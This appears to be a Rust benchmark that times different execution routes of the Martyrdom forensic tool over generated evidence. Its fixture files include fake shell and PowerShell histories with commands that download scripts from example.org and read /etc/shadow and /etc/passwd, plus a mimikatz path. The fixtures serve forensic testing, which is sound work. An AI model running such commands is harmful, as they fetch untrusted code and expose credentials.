//! Controlled head-to-head benchmark comparing batched vs streaming vs hybrid
//! multi-technique execution routes against real Martyrdom workers, DuckDB, and SQLite.

use std::{
    collections::BTreeSet,
    fs,
    path::{Path, PathBuf},
    thread,
    time::{Duration, Instant},
};

use martyrdom_api::{
    Config, NativeCore,
    ingest::{perf_metrics, perf_routes::ExecutionRoute},
    models::{CreateAnalysisRun, CreateCase, CreateDataSource},
};
use serde_json::json;
use sha2::{Digest, Sha256};

const ALL_ROUTES: &[(&str, ExecutionRoute)] = &[
    ("baseline", ExecutionRoute::Baseline),
    ("fast_batches", ExecutionRoute::FastBatches),
    ("persistent_stream", ExecutionRoute::PersistentStream),
    ("shared_stage_stream", ExecutionRoute::SharedStageStream),
    ("zero_copy_stream", ExecutionRoute::ZeroCopyStream),
    ("full_hybrid_shared", ExecutionRoute::FullHybridShared),
    ("full_hybrid_zero_copy", ExecutionRoute::FullHybridZeroCopy),
    ("full_hybrid_sharded", ExecutionRoute::FullHybridSharded),
    ("production", ExecutionRoute::Production),
];

struct BenchResult {
    route_label: &'static str,
    wall_ms: f64,
    ttfa_ms: Option<f64>,
    complete_techs: usize,
    skipped_techs: usize,
    failed_techs: usize,
    processed_inputs: u64,
    current_artifacts: u64,
    metrics: perf_metrics::PerfSnapshot,
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let scenario_filter = args.get(1).map(String::as_str).unwrap_or("all");

    let repo_root = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf();
    let bin_dir = std::env::var_os("MARTYRDOM_TECHNIQUE_BIN_DIR")
        .map(PathBuf::from)
        .unwrap_or_else(|| repo_root.join("target").join("techniques").join("debug"));
    let dev_root = repo_root.join("techniques");

    assert!(
        bin_dir.is_dir(),
        "technique binaries not found at {}",
        bin_dir.display()
    );

    println!("==========================================================================================");
    println!(" Martyrdom Technique Execution Architecture Benchmark");
    println!(" CPUs: {} | Worker binaries: {}", thread::available_parallelism().map_or(1, |n| n.get()), bin_dir.display());
    println!("==========================================================================================\n");

    let tmp_root = tempfile::tempdir().expect("create benchmark tempdir");

    // Discover which techniques are available and have compiled binaries.
    let available_ids = discover_available_techniques(tmp_root.path(), &bin_dir, &dev_root);
    println!("Discovered {} installed file-mode techniques with compiled binaries.\n", available_ids.len());

    if scenario_filter == "--seed" {
        let out_dir = PathBuf::from(args.get(2).expect("seed dir arg"));
        let ev_dir = out_dir.join("evidence");
        let data_dir = out_dir.join("data");
        let _ = fs::remove_dir_all(&out_dir);
        let file_count = build_scenario_1_many_techniques(&ev_dir);
        let techs = select_scenario_1_techniques(&available_ids);
        // Ensure default production route (no override!) is exercised.
        unsafe {
            std::env::remove_var("MARTYRDOM_EXECUTION_ROUTE");
        }
        let cfg = make_config(&data_dir, &bin_dir, &dev_root);
        let core = NativeCore::bootstrap(cfg).expect("bootstrap seed core");
        let case = core
            .create_case(CreateCase {
                name: "Streaming Perf Verification".into(),
                number: "PERF-VERIFY".into(),
                examiner: "examiner".into(),
                description: "Disposable verification case for hybrid streaming execution".into(),
            })
            .expect("create case");
        let source = core
            .create_source(
                &case.id,
                CreateDataSource {
                    name: Some("SyntheticEvidence".into()),
                    path: ev_dir.to_string_lossy().into_owned(),
                    kind: "directory".into(),
                    technique_ids: Some(Vec::new()),
                    bitlocker_unlock: None,
                },
            )
            .expect("create source");
        wait_for_all_jobs_terminal(&core, &case.id);
        let t0 = Instant::now();
        let req: CreateAnalysisRun =
            serde_json::from_value(json!({ "techniqueIds": techs })).expect("analysis req");
        let analysis = core
            .start_analysis(&case.id, &source.id, req)
            .expect("start analysis");
        wait_for_job_terminal(&core, &case.id, &analysis.job.id);
        let ms = t0.elapsed().as_secs_f64() * 1000.0;
        let facets = core
            .artifact_facets(&case.id, Some(&source.id))
            .expect("facets");
        println!(
            "Seeded disposable case at {} ({file_count} files, {} techniques, {} artifacts in {:.0} ms)",
            data_dir.display(),
            techs.len(),
            facets.total,
            ms
        );
        return;
    }

    if scenario_filter == "all" || scenario_filter == "1" {
        let ev_dir = tmp_root.path().join("evidence_s1");
        let file_count = build_scenario_1_many_techniques(&ev_dir);
        let techs = select_scenario_1_techniques(&available_ids);
        run_scenario(
            "Scenario 1: Many Techniques (28 real techniques x 600 mixed forensic files)",
            &ev_dir,
            file_count,
            &techs,
            &bin_dir,
            &dev_root,
            tmp_root.path(),
        );
    }

    if scenario_filter == "all" || scenario_filter == "2" {
        let ev_dir = tmp_root.path().join("evidence_s2");
        let file_count = build_scenario_2_high_volume(&ev_dir, 2_500);
        let techs = select_scenario_2_techniques(&available_ids);
        run_scenario(
            "Scenario 2: High File Volume Streaming (14 techniques x 2,500 files)",
            &ev_dir,
            file_count,
            &techs,
            &bin_dir,
            &dev_root,
            tmp_root.path(),
        );
        run_in_process_ceiling_probe(&ev_dir);
    }

    if scenario_filter == "all" || scenario_filter == "3" {
        let ev_dir = tmp_root.path().join("evidence_s3");
        let file_count = build_scenario_3_large_files(&ev_dir, 200, 512 * 1024);
        let techs = select_scenario_3_techniques(&available_ids);
        run_scenario(
            "Scenario 3: Large Files / Staging I/O Stress (6 broad techniques x 200 x 512 KiB = 100 MiB)",
            &ev_dir,
            file_count,
            &techs,
            &bin_dir,
            &dev_root,
            tmp_root.path(),
        );
    }
}

fn make_config(case_dir: &Path, bin_dir: &Path, dev_root: &Path) -> Config {
    let mut cfg = Config::from_native_env().expect("native config");
    cfg.data_dir = case_dir.to_path_buf();
    cfg.control_db = case_dir.join("control.sqlite");
    cfg.analytics_db = case_dir.join("analytics.duckdb");
    cfg.technique_resource_dir = case_dir.join("resources");
    cfg.technique_bin_dir = Some(bin_dir.to_path_buf());
    cfg.technique_dev_root = Some(dev_root.to_path_buf());
    cfg.analysis_worker_slots = None;
    cfg
}

fn discover_available_techniques(tmp: &Path, bin_dir: &Path, dev_root: &Path) -> BTreeSet<String> {
    let probe_dir = tmp.join("probe_cfg");
    let cfg = make_config(&probe_dir, bin_dir, dev_root);
    let core = NativeCore::bootstrap(cfg).expect("bootstrap probe core");
    let _ = fs::remove_dir_all(&probe_dir);
    core.list_techniques()
        .into_iter()
        .map(|t| t.id)
        .collect()
}

fn select_scenario_1_techniques(avail: &BTreeSet<String>) -> Vec<String> {
    let wanted = [
        // Broad scanners (match all/most files -> multi-batch + multi-technique overlap!)
        "org.martyrdom.file.type",
        "org.martyrdom.hash.lookup",
        "org.martyrdom.keyword.search",
        "org.martyrdom.extension.mismatch",
        "org.martyrdom.interesting.files",
        "org.martyrdom.encryption.detection",
        // Targeted forensic techniques across Windows / Linux / Web / Email / Dev / Apps
        "org.martyrdom.linux.shell-history",
        "org.martyrdom.linux.logs",
        "org.martyrdom.linux.auditd",
        "org.martyrdom.linux.system",
        "org.martyrdom.windows.iis",
        "org.martyrdom.windows.pca-wer",
        "org.martyrdom.windows.powershell-history",
        "org.martyrdom.windows.group-policy",
        "org.martyrdom.windows.wifi",
        "org.martyrdom.browser.extensions",
        "org.martyrdom.email.headers",
        "org.martyrdom.email.parser",
        "org.martyrdom.document.metadata",
        "org.martyrdom.archive.protection",
        "org.martyrdom.app.gaming",
        "org.martyrdom.dev.api-clients",
        "org.martyrdom.dev.jetbrains",
        "org.martyrdom.ai.ide-artifacts",
        "org.martyrdom.docker.artifacts",
        "org.martyrdom.transfer.filezilla-client",
        "org.martyrdom.cloud.sync",
        "org.martyrdom.example.metadata",
    ];
    wanted
        .into_iter()
        .filter(|id| avail.contains(*id))
        .map(String::from)
        .collect()
}

fn select_scenario_2_techniques(avail: &BTreeSet<String>) -> Vec<String> {
    let wanted = [
        "org.martyrdom.file.type",
        "org.martyrdom.hash.lookup",
        "org.martyrdom.keyword.search",
        "org.martyrdom.extension.mismatch",
        "org.martyrdom.interesting.files",
        "org.martyrdom.encryption.detection",
        "org.martyrdom.linux.shell-history",
        "org.martyrdom.linux.logs",
        "org.martyrdom.windows.iis",
        "org.martyrdom.windows.pca-wer",
        "org.martyrdom.email.headers",
        "org.martyrdom.document.metadata",
        "org.martyrdom.browser.extensions",
        "org.martyrdom.example.metadata",
    ];
    wanted
        .into_iter()
        .filter(|id| avail.contains(*id))
        .map(String::from)
        .collect()
}

fn select_scenario_3_techniques(avail: &BTreeSet<String>) -> Vec<String> {
    let wanted = [
        "org.martyrdom.file.type",
        "org.martyrdom.hash.lookup",
        "org.martyrdom.keyword.search",
        "org.martyrdom.extension.mismatch",
        "org.martyrdom.interesting.files",
        "org.martyrdom.encryption.detection",
    ];
    wanted
        .into_iter()
        .filter(|id| avail.contains(*id))
        .map(String::from)
        .collect()
}

fn write_file_checked(path: &Path, data: &[u8]) {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).unwrap();
    }
    fs::write(path, data).unwrap();
}

/// Builds ~600 realistic synthetic forensic files triggering 25+ real techniques!
fn build_scenario_1_many_techniques(root: &Path) -> usize {
    let mut n = 0usize;
    let mut add = |rel: &str, data: &[u8]| {
        write_file_checked(&root.join(rel), data);
        n += 1;
    };

    // Linux shell history, SSH, logs, auditd, system
    for u in 0..8 {
        add(
            &format!("home/user{u}/.bash_history"),
            b"ls -la\nssh admin@10.0.0.5\ncurl https://example.org/payload.sh\nsudo cat /etc/shadow\n",
        );
        add(
            &format!("home/user{u}/.zsh_history"),
            b": 1700000000:0;git status\n: 1700000010:0;scp backup.tar.gz ops@192.168.1.20:/tmp\n",
        );
        add(
            &format!("home/user{u}/.local/share/Trash/info/secret_{u}.trashinfo"),
            b"[Trash Info]\nPath=/home/user/secret.txt\nDeletionDate=2026-01-10T12:00:00\n",
        );
    }
    add(
        "var/log/auth.log",
        b"Jan 10 12:01:02 host sshd[1234]: Accepted publickey for alice from 10.1.2.3 port 51234 ssh2\nJan 10 12:02:05 host sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/bash\n",
    );
    add(
        "var/log/audit/audit.log",
        b"type=SYSCALL msg=audit(1700000001.123:45): arch=c000003e syscall=59 success=yes exit=0 pid=2001 uid=0 comm=\"curl\" exe=\"/usr/bin/curl\"\n",
    );

    // Windows IIS, PCA/WER, PowerShell history, Group Policy, Wi-Fi
    for d in 1..=10 {
        add(
            &format!("inetpub/logs/LogFiles/W3SVC1/u_ex2601{d:02}.log"),
            b"#Software: Microsoft Internet Information Services 10.0\n#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status\n2026-01-10 08:15:00 10.0.0.10 GET /admin/login.aspx id=42 443 alice 203.0.113.5 Mozilla/5.0 200\n",
        );
    }
    add(
        "Windows/appcompat/pca/PcaAppLaunchDic.txt",
        b"C:\\Tools\\mimikatz.exe|2026-01-10 09:00:00.000\nC:\\Windows\\System32\\cmd.exe|2026-01-10 09:01:00.000\n",
    );
    add(
        "Users/alice/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt",
        b"Get-ADUser -Filter *\nInvoke-WebRequest https://example.org/agent.ps1 -OutFile C:\\Temp\\a.ps1\n",
    );
    add(
        "Windows/System32/GroupPolicy/GPT.INI",
        b"[General]\r\nVersion=65537\r\ndisplayName=Default Domain Policy\r\n",
    );
    add(
        "ProgramData/Microsoft/Wlansvc/Profiles/Interfaces/wifi_corp.xml",
        b"<?xml version=\"1.0\"?><WLANProfile xmlns=\"http://www.microsoft.com/networking/WLAN/profile/v1\"><name>CorpWiFi</name><SSIDConfig><SSID><name>CorpWiFi</name></SSID></SSIDConfig><MSM><security><authEncryption><authentication>WPA2PSK</authentication><encryption>AES</encryption></authEncryption></security></MSM></WLANProfile>",
    );

    // Browser extensions, Dev/API/AI IDE/Docker/Gaming/FileZilla/Cloud
    for i in 0..10 {
        add(
            &format!("Users/alice/AppData/Local/Google/Chrome/User Data/Default/Extensions/ext{i:02}/1.0/manifest.json"),
            format!(r#"{{"manifest_version":3,"name":"TestExt{i}","version":"1.0.{i}","permissions":["tabs","storage"]}}"#).as_bytes(),
        );
    }
    add(
        "Users/alice/.cursor/mcp.json",
        br#"{"mcpServers":{"local-db":{"command":"npx","args":["-y","@modelcontextprotocol/server-sqlite"]}}}"#,
    );
    add(
        "Users/alice/AppData/Roaming/FileZilla/recentservers.xml",
        b"<?xml version=\"1.0\" encoding=\"UTF-8\"?><FileZilla3><RecentServers><Server><Host>sftp.example.org</Host><Port>22</Port><Protocol>1</Protocol><User>alice</User></Server></RecentServers></FileZilla3>",
    );
    add(
        "Users/alice/AppData/Roaming/JetBrains/IntelliJIdea2025.1/options/recentProjects.xml",
        b"<application><component name=\"RecentProjectsManager\"><option name=\"additionalInfo\"><map><entry key=\"$USER_HOME$/src/secret-repo\"/></map></option></component></application>",
    );
    add(
        "Program Files (x86)/Steam/config/loginusers.vdf",
        b"\"users\"\n{\n\t\"76561198000000001\"\n\t{\n\t\t\"AccountName\"\t\t\"alice_gamer\"\n\t\t\"PersonaName\"\t\t\"Alice\"\n\t\t\"Timestamp\"\t\t\"1700000000\"\n\t}\n}\n",
    );
    add(
        "var/lib/docker/containers/deadbeef01/config.v2.json",
        br#"{"ID":"deadbeef01","Name":"/webapp","Created":"2026-01-10T00:00:00Z","Config":{"Image":"nginx:latest","Env":["APP_ENV=prod"]}}"#,
    );
    add(
        "Users/alice/AppData/Local/Dropbox/info.json",
        br#"{"personal":{"path":"C:\\Users\\alice\\Dropbox","host":12345,"subscription_type":"Basic"}}"#,
    );

    // Emails (.eml)
    for i in 0..25 {
        add(
            &format!("Users/alice/Mail/msg_{i:03}.eml"),
            format!(
                "From: sender{i}@example.org\r\nTo: alice@corp.local\r\nSubject: Invoice #{i}\r\nDate: Sat, 10 Jan 2026 10:{:02}:00 +0000\r\nMessage-ID: <msg{i}@example.org>\r\n\r\nPlease review invoice #{i} and wire payment.\r\n",
                i % 60
            )
            .as_bytes(),
        );
    }

    // Minimal valid PNG, PDF, ZIP, JSON, TXT, LOG filler files up to 600 total
    let png_hdr: &[u8] = &[
        0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 13, b'I', b'H', b'D', b'R', 0, 0,
        0, 1, 0, 0, 0, 1, 8, 2, 0, 0, 0, 0x90, 0x77, 0x53, 0xDE,
    ];
    let pdf_body = b"%PDF-1.4\n1 0 obj << /Title (Report) /Author (Alice) >> endobj\n%%EOF\n";
    let mut payload_txt = vec![b'A'; 4096];
    payload_txt[..48].copy_from_slice(b"Forensic evidence log line password=test123456\n ");

    let mut idx = 0usize;
    drop(add);
    while n < 600 {
        let dir = format!("data/bucket_{:02}", idx % 16);
        match idx % 5 {
            0 => write_file_checked(&root.join(format!("{dir}/note_{idx:04}.txt")), &payload_txt),
            1 => write_file_checked(&root.join(format!("{dir}/img_{idx:04}.png")), png_hdr),
            2 => write_file_checked(&root.join(format!("{dir}/doc_{idx:04}.pdf")), pdf_body),
            3 => write_file_checked(
                &root.join(format!("{dir}/cfg_{idx:04}.json")),
                format!(r#"{{"id":{idx},"host":"node-{idx}.internal","status":"ok"}}"#).as_bytes(),
            ),
            // Deliberate extension mismatch (.txt with PNG magic!) to trigger extension-mismatch
            _ => write_file_checked(&root.join(format!("{dir}/sneaky_{idx:04}.txt")), png_hdr),
        }
        n += 1;
        idx += 1;
    }
    n
}

fn build_scenario_2_high_volume(root: &Path, count: usize) -> usize {
    let mut n = 0usize;
    let png_hdr: &[u8] = &[
        0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 13, b'I', b'H', b'D', b'R', 0, 0,
        0, 1, 0, 0, 0, 1, 8, 2, 0, 0, 0, 0x90, 0x77, 0x53, 0xDE,
    ];
    let pdf_body = b"%PDF-1.4\n1 0 obj << /Title (Doc) /Author (Examiner) >> endobj\n%%EOF\n";
    let mut txt_buf = vec![b'x'; 4096];
    txt_buf[..40].copy_from_slice(b"Case evidence record alpha beta gamma!\n ");

    write_file_checked(
        &root.join("home/alice/.bash_history"),
        b"whoami\nid\ncat /etc/passwd\n",
    );
    write_file_checked(
        &root.join("var/log/auth.log"),
        b"Jan 10 12:01:02 host sshd[1234]: Accepted password for alice from 10.0.0.1 port 22 ssh2\n",
    );
    write_file_checked(
        &root.join("Windows/appcompat/pca/PcaAppLaunchDic.txt"),
        b"C:\\Tools\\run.exe|2026-01-10 09:00:00.000\n",
    );
    write_file_checked(
        &root.join("inetpub/logs/LogFiles/W3SVC1/u_ex260101.log"),
        b"#Fields: date time s-ip cs-method cs-uri-stem sc-status\n2026-01-10 08:15:00 10.0.0.1 GET /index.html 200\n",
    );
    n += 4;

    let mut i = 0usize;
    while n < count {
        let bucket = format!("files/b{:02}", i % 32);
        match i % 5 {
            0 => write_file_checked(&root.join(format!("{bucket}/f_{i:05}.txt")), &txt_buf),
            1 => write_file_checked(&root.join(format!("{bucket}/f_{i:05}.png")), png_hdr),
            2 => write_file_checked(&root.join(format!("{bucket}/f_{i:05}.pdf")), pdf_body),
            3 => write_file_checked(
                &root.join(format!("{bucket}/f_{i:05}.eml")),
                format!("From: a{i}@ex.org\r\nTo: b@ex.org\r\nSubject: S{i}\r\n\r\nHello {i}\r\n")
                    .as_bytes(),
            ),
            _ => write_file_checked(&root.join(format!("{bucket}/mismatch_{i:05}.txt")), png_hdr),
        }
        i += 1;
        n += 1;
    }
    n
}

fn build_scenario_3_large_files(root: &Path, count: usize, size_bytes: usize) -> usize {
    let mut payload = vec![0x41u8; size_bytes];
    // Give half PNG magic and half plain text so file-type/hash/keyword/encryption-detection all scan real bytes.
    let mut png_payload = vec![0x55u8; size_bytes];
    png_payload[..8].copy_from_slice(&[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A]);
    for i in 0..count {
        let dir = format!("large/g{:02}", i % 8);
        if i % 2 == 0 {
            payload[0..8].copy_from_slice(&(i as u64).to_le_bytes());
            write_file_checked(&root.join(format!("{dir}/blob_{i:04}.txt")), &payload);
        } else {
            png_payload[16..24].copy_from_slice(&(i as u64).to_le_bytes());
            write_file_checked(&root.join(format!("{dir}/img_{i:04}.png")), &png_payload);
        }
    }
    count
}

fn run_single_route(
    route_env: &str,
    route: ExecutionRoute,
    evidence_dir: &Path,
    techniques: &[String],
    bin_dir: &Path,
    dev_root: &Path,
    work_root: &Path,
    tag: &str,
) -> BenchResult {
    // SAFETY: single-threaded benchmark orchestrator sets route env before calling `start_analysis`.
    unsafe {
        std::env::set_var("MARTYRDOM_EXECUTION_ROUTE", route_env);
    }

    let case_dir = work_root.join(format!("run_{tag}_{route_env}"));
    let _ = fs::remove_dir_all(&case_dir);
    let cfg = make_config(&case_dir, bin_dir, dev_root);
    let core = NativeCore::bootstrap(cfg).expect("bootstrap core");

    let case = core
        .create_case(CreateCase {
            name: format!("Perf {tag} {route_env}"),
            number: "PERF-001".into(),
            examiner: "bench".into(),
            description: String::new(),
        })
        .expect("create case");

    // Step 1: Index directory WITHOUT techniques so indexing time is excluded and identical across routes!
    let source = core
        .create_source(
            &case.id,
            CreateDataSource {
                name: Some("SyntheticEvidence".into()),
                path: evidence_dir.to_string_lossy().into_owned(),
                kind: "directory".into(),
                technique_ids: Some(Vec::new()),
                bitlocker_unlock: None,
            },
        )
        .expect("create source");

    // Wait for indexing job to finish.
    wait_for_all_jobs_terminal(&core, &case.id);

    // Step 2: Reset profiling counters and time ONLY the technique analysis run!
    perf_metrics::reset_and_enable();
    let t0 = Instant::now();
    let req: CreateAnalysisRun =
        serde_json::from_value(json!({ "techniqueIds": techniques })).expect("analysis req");
    let analysis = core
        .start_analysis(&case.id, &source.id, req)
        .expect("start analysis");
    let parent_job_id = analysis.job.id.clone();

    wait_for_job_terminal(&core, &case.id, &parent_job_id);
    let wall_ms = t0.elapsed().as_secs_f64() * 1000.0;
    let metrics = perf_metrics::snapshot();

    let runs = core
        .list_technique_runs(&case.id, &source.id)
        .expect("list runs");
    let complete_techs = runs.iter().filter(|r| r.status == "complete").count();
    let skipped_techs = runs.iter().filter(|r| r.status == "skipped").count();
    let failed_techs = runs.iter().filter(|r| r.status == "failed").count();
    let processed_inputs: u64 = runs.iter().map(|r| r.processed).sum();
    let facets = core
        .artifact_facets(&case.id, Some(&source.id))
        .expect("artifact facets");
    let current_artifacts = facets.total.parse::<u64>().unwrap_or(0);

    drop(core);
    let _ = fs::remove_dir_all(&case_dir);

    BenchResult {
        route_label: route.label(),
        wall_ms,
        ttfa_ms: metrics.ttfa_ms,
        complete_techs,
        skipped_techs,
        failed_techs,
        processed_inputs,
        current_artifacts,
        metrics,
    }
}

fn wait_for_all_jobs_terminal(core: &NativeCore, case_id: &str) {
    loop {
        let jobs = core.list_jobs(case_id).expect("list jobs");
        if !jobs.is_empty()
            && jobs
                .iter()
                .all(|j| matches!(j.status.as_str(), "complete" | "failed" | "skipped" | "cancelled"))
        {
            return;
        }
        thread::sleep(Duration::from_millis(5));
    }
}

fn wait_for_job_terminal(core: &NativeCore, case_id: &str, job_id: &str) {
    loop {
        let jobs = core.list_jobs(case_id).expect("list jobs");
        if jobs
            .iter()
            .find(|j| j.id == job_id)
            .is_some_and(|j| {
                matches!(
                    j.status.as_str(),
                    "complete" | "failed" | "skipped" | "cancelled"
                )
            })
        {
            return;
        }
        thread::sleep(Duration::from_millis(5));
    }
}

fn run_scenario(
    title: &str,
    evidence_dir: &Path,
    file_count: usize,
    techniques: &[String],
    bin_dir: &Path,
    dev_root: &Path,
    work_root: &Path,
) {
    println!("------------------------------------------------------------------------------------------");
    println!("{title}");
    println!("  Files: {file_count} | Selected techniques: {}", techniques.len());
    println!("------------------------------------------------------------------------------------------");

    // Warm page cache for the evidence directory so Route A doesn't pay cold-disk penalty.
    warm_directory_cache(evidence_dir);

    let mut results = Vec::new();
    let tag = format!("s_{file_count}_{}", techniques.len());
    for &(env_name, route) in ALL_ROUTES {
        let res = run_single_route(
            env_name,
            route,
            evidence_dir,
            techniques,
            bin_dir,
            dev_root,
            work_root,
            &tag,
        );
        results.push(res);
    }

    let base_wall = results[0].wall_ms.max(0.001);
    let base_arts = results[0].current_artifacts;

    println!(
        "{:<42} | {:>8} | {:>6} | {:>7} | {:>6} | {:>8} | {:>9} | {:>8} | {:>9}",
        "Route", "Wall ms", "Speed", "TTFA ms", "Spawns", "Staged#", "Stage MiB", "DuckDB#", "Artifacts"
    );
    println!("{}", "-".repeat(122));
    for r in &results {
        let speedup = base_wall / r.wall_ms.max(0.001);
        let ttfa = r
            .ttfa_ms
            .map(|v| format!("{v:>7.0}"))
            .unwrap_or_else(|| "    n/a".into());
        let stage_mib = r.metrics.bytes_staged as f64 / (1024.0 * 1024.0);
        let parity = if r.current_artifacts == base_arts {
            ""
        } else {
            "*"
        };
        println!(
            "{:<42} | {:>8.0} | {:>5.2}x | {} | {:>6} | {:>8} | {:>9.1} | {:>8} | {:>8}{}",
            r.route_label,
            r.wall_ms,
            speedup,
            ttfa,
            r.metrics.worker_spawns,
            r.metrics.files_staged,
            stage_mib,
            r.metrics.duckdb_append_calls,
            r.current_artifacts,
            parity,
        );
    }

    println!("\nPhase CPU/Thread Time Breakdown (cumulative ms across threads):");
    println!(
        "{:<42} | {:>8} | {:>9} | {:>8} | {:>8} | {:>9} | {:>9} | {:>9} | {:>6}/{}/{}",
        "Route", "Select", "Stage", "Cleanup", "Spawn", "DuckApp", "DuckProm", "SQLite", "Ok", "Sk", "Fl"
    );
    println!("{}", "-".repeat(128));
    for r in &results {
        println!(
            "{:<42} | {:>8.0} | {:>9.0} | {:>8.0} | {:>8.0} | {:>9.0} | {:>9.0} | {:>9.0} | {:>6}/{}/{}",
            r.route_label,
            r.metrics.selection_ms,
            r.metrics.staging_ms,
            r.metrics.cleanup_ms,
            r.metrics.spawn_ms,
            r.metrics.duckdb_append_ms,
            r.metrics.duckdb_promote_ms,
            r.metrics.sqlite_persist_ms,
            r.complete_techs,
            r.skipped_techs,
            r.failed_techs,
        );
    }
    println!();
}

fn warm_directory_cache(dir: &Path) {
    let mut stack = vec![dir.to_path_buf()];
    let mut buf = Vec::new();
    while let Some(d) = stack.pop() {
        if let Ok(entries) = fs::read_dir(d) {
            for e in entries.flatten() {
                let p = e.path();
                if p.is_dir() {
                    stack.push(p);
                } else if let Ok(bytes) = fs::read(&p) {
                    buf.clear();
                    buf.extend_from_slice(&bytes[..bytes.len().min(64)]);
                }
            }
        }
    }
}

/// Route F Micro-Probe: Measures pure in-process multi-threaded SHA-256 + magic classification
/// directly over the 2,500 files (zero IPC, zero process spawn, zero staging copies)
/// to quantify the theoretical ceiling of eliminating worker process boundaries for core scanners.
fn run_in_process_ceiling_probe(evidence_dir: &Path) {
    let mut paths = Vec::new();
    let mut stack = vec![evidence_dir.to_path_buf()];
    while let Some(d) = stack.pop() {
        if let Ok(entries) = fs::read_dir(d) {
            for e in entries.flatten() {
                let p = e.path();
                if p.is_dir() {
                    stack.push(p);
                } else {
                    paths.push(p);
                }
            }
        }
    }

    let threads = thread::available_parallelism().map_or(4, |n| n.get()).min(12);
    let t0 = Instant::now();
    let chunk_size = (paths.len() + threads - 1) / threads;
    let total_hashed: usize = thread::scope(|s| {
        let mut handles = Vec::new();
        for chunk in paths.chunks(chunk_size.max(1)) {
            handles.push(s.spawn(move || {
                let mut count = 0usize;
                for p in chunk {
                    if let Ok(bytes) = fs::read(p) {
                        let _magic = if bytes.starts_with(b"\x89PNG") {
                            "image/png"
                        } else if bytes.starts_with(b"%PDF-") {
                            "application/pdf"
                        } else {
                            "text/plain"
                        };
                        let mut hasher = Sha256::new();
                        hasher.update(&bytes);
                        let _digest = hasher.finalize();
                        count += 1;
                    }
                }
                count
            }));
        }
        handles.into_iter().map(|h| h.join().unwrap()).sum()
    });
    let elapsed_ms = t0.elapsed().as_secs_f64() * 1000.0;
    println!(
        "Route F Ceiling Probe (In-Process {threads}-thread magic + SHA-256 on {total_hashed} files, no IPC/DB): {:.1} ms\n",
        elapsed_ms
    );
}
